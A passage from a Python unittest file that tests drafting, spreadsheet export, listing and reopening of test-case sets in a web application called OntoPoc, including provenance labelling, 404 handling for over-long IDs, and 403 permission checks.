            conn.close()
        self.assertEqual(exported(), (cells, provenance))

    def test_a_set_drafted_without_records_never_says_observed_run_and_says_where_the_check_needs_runs(self):
        """Merge of #195: a set drafted from the confirmed clauses alone, with no executed records. No cell is "observed run" (the model's "observed" counts as a
        default, and the check saw no run); an expected value of a case the check calls "needs a look: no run evidence" says so in the provenance sheet, and
        the note says no records were used and how many cases need a look."""
        self.begin({'R1.1': [R11_POSITIVE, R11_NEGATIVE]})
        made = self.draft(['R1.1'], headers=EN, records=None)['set']
        self.assertIsNone(made['records'])
        unrun = [c['id'] for c in made['cases'] if c['verdict'] == 'needs_runs']
        self.assertTrue(unrun, [c['verdict'] for c in made['cases']])
        self.ready()
        status, _, data = self.export(made['id'])
        self.assertEqual(status, 200, data)
        book = openpyxl.load_workbook(io.BytesIO(data))
        provenance = rows_of(book['OntoPoc provenance'])[1:]
        self.assertNotIn('observed run', [r[4] for r in provenance])
        expected = {r[2]: r for r in provenance if r[0] == 'Test cases' and r[3] == 'Expected result'}
        for case in made['cases']:
            said = expected[case['id']][5] or ''
            self.assertEqual(said.startswith('needs a look: no run evidence'), case['id'] in unrun, (case['id'], said))
        note = {r[0]: r[1] for r in rows_of(book['OntoPoc note']) if r and r[0]}
        self.assertTrue(note['Executed records'].startswith('none: drafted from the confirmed clauses alone'), note['Executed records'])
        self.assertIn(f'{len(unrun)} of {len(made["cases"])} cases: needs a look: no run evidence', note['Executed records'])

    def test_a_set_number_too_long_is_not_found_not_a_server_error(self):
        made = self.draft_set()
        self.ready()
        self.assertEqual(self.export('9' * 25)[0], 404)
        self.ok(self.bob.get(f'{SETS}?id={"9" * 25}'), 404)
        self.assertEqual(self.export(made['id'])[0], 200)

    def test_the_export_is_for_a_builder_no_rule_limits(self):
        made = self.draft_set()
        self.ready()
        self.assertEqual(self.export(made['id'], who=self.vera)[0], 403)


class PickAndReopenTests(TemplateCase):
    def test_the_choices_list_the_clauses_vocabularies_and_state_maps(self):
        self.begin()
        got = self.ok(self.bob.get(f'{CHOICES}?document={url_quote(self.doc["id"], safe="")}'))
        ids = [c['id'] for c in got['clauses']]
        self.assertEqual([i for i in ids if i.startswith('R1.')], ['R1.1', 'R1.2', 'R1.3'])   # every label the drafter takes, in the document's order
        self.assertIn('R12.2', ids)
        self.assertTrue(all(c['text'] for c in got['clauses']))
        cited = list(dict.fromkeys(e['clause'] for e in ITEMS if e['clause'] != 'R12.2'))   # R12.2 fits no form: its item stays a question, never confirmed
        self.assertEqual(got['default_clauses'], [c for c in ids if c in cited])   # those the confirmed rule items cite (#195: drafting rests on them only)
        self.assertNotIn('R12.2', got['default_clauses'])
        self.assertIn('term', [v['id'] for v in got['vocabularies']])
        self.assertIn(STATES, [{'type': s['type'], 'column': s['column']} for s in got['states']])
        self.assertEqual(got['defaults'], {'vocabulary': 'term', 'states': STATES})
        self.ok(self.bob.get(f'{CHOICES}?document=document%3Anothing'), 404)
        self.ok(self.vera.get(f'{CHOICES}?document={url_quote(self.doc["id"], safe="")}'), 403)

    def test_past_sets_are_listed_newest_first_and_reopened(self):
        self.begin({'R1.1': [R11_POSITIVE], 'R1.2': [R11_NEGATIVE]})
        first = self.draft(['R1.1'])['set']
        second = self.draft(['R1.1', 'R1.2'])['set']
        listed = self.ok(self.bob.get(HISTORY))['sets']
        self.assertEqual([s['id'] for s in listed], [second['id'], first['id']])
        self.assertEqual((listed[0]['cases'], listed[0]['current'], listed[1]['current']), (len(second['cases']), True, False))
        self.assertEqual((listed[1]['document'], listed[1]['by'], listed[1]['defaults']['count']), (self.doc['id'], 'Ann', first['defaults']['count']))
        self.assertNotIn(R11_POSITIVE['purpose'], json.dumps(listed))   # counts and names only: the cases' words are read when a set is reopened
        reopened = self.ok(self.bob.get(f'{SETS}?id={first["id"]}'))['set']
        self.assertEqual(([c['purpose'] for c in reopened['cases']], reopened['current']), ([R11_POSITIVE['purpose']], False))
        self.ok(self.bob.get(f'{SETS}?id=987654'), 404)
        self.ok(self.vera.get(HISTORY), 403)


if __name__ == '__main__':
    unittest.main()
